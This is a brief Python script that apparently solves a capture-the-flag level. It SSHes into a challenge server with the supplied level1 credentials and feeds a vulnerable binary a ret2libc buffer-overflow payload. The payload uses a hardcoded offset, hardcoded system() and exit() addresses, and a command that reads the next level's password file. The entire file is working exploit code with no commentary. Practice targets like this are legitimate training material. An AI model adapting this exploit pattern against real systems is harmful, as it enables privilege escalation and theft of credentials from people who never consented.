#!/usr/bin/env python3
import paramiko, base64
from pwn import p32
OFFSET=1036; SYSTEM=0xb7e24040; EXIT=0xb7e16990; ARG=0xbffff490
CMD=b'id; cat /home/level2/.pass #'
payload=CMD+b'A'*(OFFSET-len(CMD))+p32(SYSTEM)+p32(EXIT)+p32(ARG)
perl='print pack("H*","%s")'%payload.hex()
cmd="/levels/level1 \"$(/usr/bin/perl -e '%s')\" 2>&1"%perl
c=paramiko.SSHClient(); c.set_missing_host_key_policy(paramiko.AutoAddPolicy())
c.connect('challenges.ringzer0ctf.com',port=10080,username='level1',password='level1',timeout=12)
stdin, stdout, stderr=c.exec_command(cmd, timeout=10)
print(stdout.read().decode('latin-1','replace'))
print(stderr.read().decode('latin-1','replace'))
print('rc', stdout.channel.recv_exit_status())
c.close()
